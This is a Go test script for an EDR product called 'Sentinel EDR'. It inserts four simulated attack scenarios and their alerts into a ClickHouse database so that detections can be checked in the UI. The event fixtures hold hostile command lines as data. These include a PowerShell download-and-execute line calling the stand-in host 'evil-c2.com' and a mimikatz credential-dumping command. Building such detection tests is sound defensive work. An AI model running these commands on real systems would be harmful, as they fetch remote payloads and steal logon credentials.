//go:build ignore

package main

import (
	"context"
	"encoding/json"
	"fmt"
	"log"
	"time"

	"github.com/ClickHouse/clickhouse-go/v2"
)

type TestEvent struct {
	EventID     string `json:"event_id"`
	HostID      string `json:"host_id"`
	EventType   string `json:"event_type"`
	Timestamp   int64  `json:"timestamp"`
	PID         int    `json:"pid"`
	Name        string `json:"name"`
	Path        string `json:"path"`
	CommandLine string `json:"command_line"`
	ParentName  string `json:"parent_name"`
	ParentPID   int    `json:"parent_pid"`
	User        string `json:"user"`
}

type TestAlert struct {
	AlertID       string `json:"alert_id"`
	HostID        string `json:"host_id"`
	Severity      string `json:"severity"`
	Title         string `json:"title"`
	Description   string `json:"description"`
	DetectionType string `json:"detection_type"`
	RuleID        string `json:"rule_id"`
	Score         int32  `json:"score"`
	Timestamp     int64  `json:"timestamp"`
	Status        string `json:"status"`
}

func main() {
	fmt.Println("===================================================")
	fmt.Println("SENTINEL EDR - Test de Ingestion Directa a ClickHouse")
	fmt.Println("===================================================")
	fmt.Println()

	// Connect to ClickHouse
	conn := clickhouse.Open(&clickhouse.Options{
		Addr: []string{"127.0.0.1:9000"},
		Auth: clickhouse.Auth{
			Database: "sentinel",
			Username: "sentinel",
			Password: "sentinel",
		},
	})
	defer conn.Close()

	ctx := context.Background()

	// Verify connection
	if err := conn.Ping(ctx); err != nil {
		log.Fatalf("Failed to connect to ClickHouse: %v", err)
	}
	fmt.Println("[+] Conectado a ClickHouse")

	// Test scenarios
	testScenarios := []struct {
		name        string
		events      []TestEvent
		alerts      []TestAlert
		description string
	}{
		{
			name: "Proceso Sospechoso",
			events: []TestEvent{
				{
					EventID:     fmt.Sprintf("test_suspicious_%d", time.Now().UnixNano()),
					HostID:      "TEST-HOST-001",
					EventType:   "process",
					Timestamp:   time.Now().Unix(),
					PID:         12345,
					Name:        "svch0st.exe",
					Path:        "C:\\Temp\\svch0st.exe",
					CommandLine: "powershell -encodedcommand SQBFAFgAIAAoAE4AZQB3AC0A",
					ParentName:  "cmd.exe",
					ParentPID:   1234,
					User:        "TEST\\Admin",
				},
			},
			alerts: []TestAlert{
				{
					AlertID:       fmt.Sprintf("alert_suspicious_%d", time.Now().UnixNano()),
					HostID:        "TEST-HOST-001",
					Severity:      "high",
					Title:         "Suspicious PowerShell Activity",
					Description:   "PowerShell executed with encoded arguments detected",
					DetectionType: "process_creation",
					RuleID:        "edr-001",
					Score:         75,
					Timestamp:     time.Now().Unix(),
					Status:        "new",
				},
			},
			description: "Simula proceso malicioso con PowerShell encodeado",
		},
		{
			name: "Conexion C2",
			events: []TestEvent{
				{
					EventID:     fmt.Sprintf("test_c2_%d", time.Now().UnixNano()),
					HostID:      "TEST-HOST-001",
					EventType:   "network",
					Timestamp:   time.Now().Unix(),
					PID:         4321,
					Name:        "powershell.exe",
					Path:        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
					CommandLine: "powershell -nop -w hidden -c \"IEX ((new-object net.webclient).downloadstring('http://evil-c2.com/payload'))\"",
				},
			},
			alerts: []TestAlert{
				{
					AlertID:       fmt.Sprintf("alert_c2_%d", time.Now().UnixNano()),
					HostID:        "TEST-HOST-001",
					Severity:      "critical",
					Title:         "C2 Communication Detected",
					Description:   "Connection to known malicious IP address detected",
					DetectionType: "network_connection",
					RuleID:        "edr-010",
					Score:         95,
					Timestamp:     time.Now().Unix(),
					Status:        "new",
				},
			},
			description: "Simula conexion a servidor C2 malicioso",
		},
		{
			name: "Credential Dumping",
			events: []TestEvent{
				{
					EventID:     fmt.Sprintf("test_mimikatz_%d", time.Now().UnixNano()),
					HostID:      "TEST-HOST-001",
					EventType:   "process",
					Timestamp:   time.Now().Unix(),
					PID:         9999,
					Name:        "mimikatz.exe",
					Path:        "C:\\Temp\\mimikatz.exe",
					CommandLine: "mimikatz.exe sekurlsa::logonpasswords",
					ParentName:  "cmd.exe",
					ParentPID:   1234,
					User:        "TEST\\Admin",
				},
			},
			alerts: []TestAlert{
				{
					AlertID:       fmt.Sprintf("alert_mimikatz_%d", time.Now().UnixNano()),
					HostID:        "TEST-HOST-001",
					Severity:      "critical",
					Title:         "Credential Dumping Activity",
					Description:   "Mimikatz or credential dumping tool detected",
					DetectionType: "process_creation",
					RuleID:        "edr-007",
					Score:         90,
					Timestamp:     time.Now().Unix(),
					Status:        "new",
				},
			},
			description: "Simula herramienta de extraccion de credenciales",
		},
		{
			name: "Ransomware Activity",
			events: []TestEvent{
				{
					EventID:     fmt.Sprintf("test_ransomware_%d", time.Now().UnixNano()),
					HostID:      "TEST-HOST-001",
					EventType:   "process",
					Timestamp:   time.Now().Unix(),
					PID:         8888,
					Name:        "ransomware.exe",
					Path:        "C:\\Users\\Admin\\Downloads\\ransomware.exe",
					CommandLine: "ransomware.exe --encrypt-all --key=random",
					ParentName:  "explorer.exe",
					ParentPID:   1234,
					User:        "TEST\\Admin",
				},
			},
			alerts: []TestAlert{
				{
					AlertID:       fmt.Sprintf("alert_ransomware_%d", time.Now().UnixNano()),
					HostID:        "TEST-HOST-001",
					Severity:      "critical",
					Title:         "Ransomware File Encryption",
					Description:   "Mass file encryption activity detected - possible ransomware attack",
					DetectionType: "file_activity",
					RuleID:        "edr-006",
					Score:         100,
					Timestamp:     time.Now().Unix(),
					Status:        "new",
				},
			},
			description: "Simula actividad de ransomware",
		},
	}

	for _, scenario := range testScenarios {
		fmt.Printf("\n[+] Ejecutando escenario: %s\n", scenario.name)
		fmt.Printf("    Descripcion: %s\n", scenario.description)

		// Insert events
		for _, event := range scenario.events {
			eventJSON, _ := json.Marshal(event)
			var processName, protocol, localAddr, remoteAddr string
			var localPort, remotePort int

			if event.EventType == "network" {
				processName = event.Name
				protocol = "TCP"
				localAddr = "192.168.1.100"
				remoteAddr = "91.219.236.166"
				localPort = 54321
				remotePort = 4444
			}

			query := `
				INSERT INTO sentinel.events (
					event_id, host_id, event_type, timestamp,
					pid, name, path, command_line, parent_name, parent_pid, user,
					protocol, local_address, local_port, remote_address, remote_port, state, process_name
				) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
			`

			err := conn.Exec(ctx, query,
				event.EventID, event.HostID, event.EventType, event.Timestamp,
				event.PID, event.Name, event.Path, event.CommandLine, event.ParentName, event.ParentPID, event.User,
				protocol, localAddr, localPort, remoteAddr, remotePort, "ESTABLISHED", processName,
			)
			if err != nil {
				log.Printf("    [-] Error insertando evento: %v", err)
			} else {
				fmt.Printf("    [+] Evento insertado: %s\n", event.EventID)
			}
		}

		// Insert alerts
		for _, alert := range scenario.alerts {
			query := `
				INSERT INTO sentinel.alerts (
					alert_id, host_id, severity, title, description,
					detection_type, rule_id, score, timestamp, status
				) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
			`

			err := conn.Exec(ctx, query,
				alert.AlertID, alert.HostID, alert.Severity, alert.Title, alert.Description,
				alert.DetectionType, alert.RuleID, alert.Score, alert.Timestamp, alert.Status,
			)
			if err != nil {
				log.Printf("    [-] Error insertando alerta: %v", err)
			} else {
				fmt.Printf("    [+] Alerta insertada: %s (%s)\n", alert.Title, alert.Severity)
			}
		}

		time.Sleep(500 * time.Millisecond)
	}

	// Show summary
	fmt.Println("\n==================================================")
	fmt.Println("RESUMEN DE LA PRUEBA")
	fmt.Println("==================================================")
	fmt.Println()
	fmt.Println("Eventos y alertas insertados en ClickHouse.")
	fmt.Println()
	fmt.Println("Para verificar en la UI:")
	fmt.Println("  1. Abre http://localhost:3002")
	fmt.Println("  2. Revisa la seccion de ALERTAS")
	fmt.Println("  3. Deberias ver las alertas generadas:")
	fmt.Println("     - Suspicious PowerShell Activity (high)")
	fmt.Println("     - C2 Communication Detected (critical)")
	fmt.Println("     - Credential Dumping Activity (critical)")
	fmt.Println("     - Ransomware File Encryption (critical)")
	fmt.Println()
	fmt.Println("Endpoints API para verificar directamente:")
	fmt.Println("  GET http://localhost:8080/api/v1/alerts")
	fmt.Println("  GET http://localhost:8080/api/v1/events")
	fmt.Println("  GET http://localhost:8080/api/v1/stats")
	fmt.Println()
}
